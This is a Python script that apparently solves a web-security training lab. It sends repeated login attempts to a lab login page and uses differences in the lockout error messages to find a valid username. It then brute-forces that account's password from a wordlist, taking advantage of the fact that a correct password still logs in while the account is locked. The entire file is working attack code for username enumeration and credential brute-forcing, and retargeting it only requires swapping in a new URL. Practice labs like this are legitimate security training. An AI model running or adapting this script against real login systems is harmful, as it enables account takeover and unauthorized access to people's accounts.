"""
Task: Enumerate a valid username and brute force its password.

Description:
    The script first identifies a valid username by sending multiple login attempts for each username. Valid usernames trigger a
    different error message after several failed attempts due to account lock behavior.

    After identifying the valid username, the script performs apassword brute force using a wordlist. Even if the account becomes
    temporarily locked after multiple failures, submitting the correctpassword still results in a successful login, allowing the script
    to detect the valid credentials.
"""

import requests, sys
from bs4 import BeautifulSoup

session = requests.session()
url = 'https://0a7200d803cee13880c299bd0020006a.web-security-academy.net/login'

def username_enumeration():
    with open('./credentials/usernames.txt') as f:
        password = 'password'
        for line in f:
            username = line.strip()
            payload = {
                'username': username,
                'password': password
            }
            for _ in range(0,4):
                r = session.post(url, data=payload)
                if 'Invalid username or password' not in r.text:
                    print(f"[*] found valid user, {username}")
                    sys.exit(0)

def password_bruteforce_account_blocking(username):
    with open('./credentials/passwords.txt') as f:
        for line in f:
            password = line.strip()
            payload = {
                'username': username,
                'password': password
            }
            reponse = session.post(url, data=payload)

            soup = BeautifulSoup(reponse.text, 'html.parser')
            error_message = soup.find('p', class_='is-warning')
            if error_message:
                error_message = error_message.get_text(strip=True)
                print(f"[*] Trying {password.ljust(10)}, error message: {error_message}")
            else:
                print(f"\n\n\n[*] Valid credentials, {username}:{password}")
                sys.exit(0)
            

password_bruteforce_account_blocking('info')
            
